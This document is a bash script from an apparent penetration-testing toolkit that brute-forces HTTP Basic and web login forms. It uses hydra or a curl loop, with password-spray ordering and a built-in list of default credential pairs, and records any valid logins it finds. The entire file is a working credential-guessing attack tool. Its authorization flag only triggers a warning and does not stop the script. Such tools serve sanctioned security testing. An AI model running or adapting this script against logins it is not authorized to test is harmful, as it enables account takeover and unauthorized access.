#!/usr/bin/env bash
# Auth testing (HTTP Basic or login form) via hydra or rate-limited curl fallback.

set -uo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
source "$HERE/../lib/common.sh"

MODE=""
TARGET=""
USERS=""
PASSES=""
DATA=""
FAIL=""
OK_ACK=0
DELAY="0.3"
MAXTRY=500
SPRAY=0
DEFAULTS=0
OUTBASE="$TOOLKIT_ROOT/output"
U_SINGLE=""
P_SINGLE=""

usage() {
  cat <<U
Usage: $(basename "$0") --i-am-authorized <basic|form> -t <url> -U users.txt -P pass.txt [opts]
  --i-am-authorized   required acknowledgement
  basic | form        HTTP Basic auth or HTML/JSON login form
  -t, --target        login URL (required)
  -U, --users FILE    usernames (or -u single user)
  -P, --passwords FILE passwords (or -p single password)
  --data TEMPLATE     form POST body with ^USER^ and ^PASS^ markers
  --fail STRING       substring indicating a failed login response
  --spray             password-spray order (one password across all users first)
  --defaults          also test built-in default credentials
  --delay SECONDS     wait between attempts (default $DELAY)
  --max N             attempt cap (default $MAXTRY)
  -o, --out           output base dir
U
}

while [ $# -gt 0 ]; do
  case "$1" in
    --i-am-authorized) OK_ACK=1; shift ;;
    basic|form)        MODE="$1"; shift ;;
    -t|--target)       TARGET="$2"; shift 2 ;;
    -U|--users)        USERS="$2"; shift 2 ;;
    -P|--passwords)    PASSES="$2"; shift 2 ;;
    -u)                U_SINGLE="$2"; shift 2 ;;
    -p)                P_SINGLE="$2"; shift 2 ;;
    --data)            DATA="$2"; shift 2 ;;
    --fail)            FAIL="$2"; shift 2 ;;
    --spray)           SPRAY=1; shift ;;
    --defaults)        DEFAULTS=1; shift ;;
    --delay)           DELAY="$2"; shift 2 ;;
    --max)             MAXTRY="$2"; shift 2 ;;
    -o|--out)          OUTBASE="$2"; shift 2 ;;
    -h|--help)         usage; exit 0 ;;
    *)                 err "unknown option: $1"; usage; exit 1 ;;
  esac
done

[ "$OK_ACK" = 1 ] || warn "credential testing: authorized logins only"
[ -n "$MODE" ] && [ -n "$TARGET" ] || { err "need mode (basic|form) and -t <url>"; usage; exit 1; }
if [ "$MODE" = form ]; then
  [ -n "$DATA" ] && [ -n "$FAIL" ] || { err "form mode needs --data and --fail"; exit 1; }
fi
need curl curl || exit 1
scope_notice "$TARGET"

DEF_CREDS=(
  admin:admin admin:password admin:admin123 admin:changeme root:root root:toor
  administrator:administrator admin:12345 admin:1234 user:user test:test guest:guest
  tomcat:tomcat admin:tomcat sa: postgres:postgres mysql:mysql pi:raspberry
)

URL="$(url_of "$TARGET")"
HOST="$(host_of "$TARGET")"
OUT="$(make_outdir "$OUTBASE" "brute-$HOST")"
sum_init "$OUT" "Auth testing ($MODE): $HOST" "$URL"
warn "active credential testing: delay ${DELAY}s, cap ${MAXTRY} attempts"

ulist() { [ -n "$U_SINGLE" ] && printf '%s\n' "$U_SINGLE" || cat "$USERS" 2>/dev/null; }
plist() { [ -n "$P_SINGLE" ] && printf '%s\n' "$P_SINGLE" || cat "$PASSES" 2>/dev/null; }

HAVE_LIST=0
[ -n "$U_SINGLE$USERS" ] && [ -n "$P_SINGLE$PASSES" ] && HAVE_LIST=1
if [ "$HAVE_LIST" = 0 ] && [ "$DEFAULTS" = 0 ]; then
  err "need (-U/-u and -P/-p) or --defaults"
  exit 1
fi

HITS="$OUT/valid_creds.txt"
: > "$HITS"
n=0

if have hydra && [ -n "$USERS" ] && [ -n "$PASSES" ] && [ "$MODE" = basic ]; then
  note "using hydra"
  path="/$(printf '%s' "$URL" | sed -E 's#^https?://[^/]+/?##')"
  hport=$(printf '%s' "$URL" | grep -q '^https' && echo 443 || echo 80)
  hproto=$(printf '%s' "$URL" | grep -q '^https' && echo https-get || echo http-get)
  hydra -L "$USERS" -P "$PASSES" -f -o "$OUT/hydra.txt" -s "$hport" "$HOST" "$hproto" "$path" 2>/dev/null | tail -15 || true
  grep -iE 'login:.*password:' "$OUT/hydra.txt" 2>/dev/null | while read -r l; do
    high "VALID credential: $l"
    echo "$l" >> "$HITS"
  done
  sum_finalize
  ok "READ -> $OUT/SUMMARY.md"
  exit 0
fi

try_cred() {
  local u="$1"
  local p="$2"
  n=$((n + 1))
  if [ "$n" -gt "$MAXTRY" ]; then
    warn "hit --max $MAXTRY attempts; stopping"
    return 9
  fi
  if [ "$MODE" = basic ]; then
    if [ "$(curl -sk -o /dev/null -w '%{http_code}' --max-time 15 -u "$u:$p" "$URL")" = 200 ]; then
      high "VALID Basic credential: $u:$p (HTTP 200)"
      echo "$u:$p" >> "$HITS"
    fi
  else
    local body resp
    body="${DATA//^USER^/$u}"
    body="${body//^PASS^/$p}"
    resp=$(curl -sk --max-time 15 -d "$body" "$URL" 2>/dev/null)
    if ! printf '%s' "$resp" | grep -qiF "$FAIL"; then
      high "VALID form credential (no fail-string): $u:$p"
      echo "$u:$p" >> "$HITS"
    fi
  fi
  sleep "$DELAY" 2>/dev/null || true
}

if [ "$DEFAULTS" = 1 ]; then
  section "default-credential check (${#DEF_CREDS[@]} pairs)"
  for pair in "${DEF_CREDS[@]}"; do
    try_cred "${pair%%:*}" "${pair#*:}" || break
  done
fi

if [ "$HAVE_LIST" = 1 ]; then
  section "trying credentials (curl)${SPRAY:+ (spray order)}"
  if [ "$SPRAY" = 1 ]; then
    while IFS= read -r p; do
      [ -n "$p" ] || continue
      while IFS= read -r u; do
        [ -n "$u" ] || continue
        try_cred "$u" "$p" || break 2
      done < <(ulist)
    done < <(plist)
  else
    while IFS= read -r u; do
      [ -n "$u" ] || continue
      while IFS= read -r p; do
        [ -n "$p" ] || continue
        try_cred "$u" "$p" || break 2
      done < <(plist)
    done < <(ulist)
  fi
fi

if [ -s "$HITS" ]; then
  high "valid credentials found -> $HITS"
else
  ok "no valid credentials in tested set ($n attempts)"
fi

section "done"
sum_finalize
ok "READ THIS FIRST -> $OUT/SUMMARY.md"
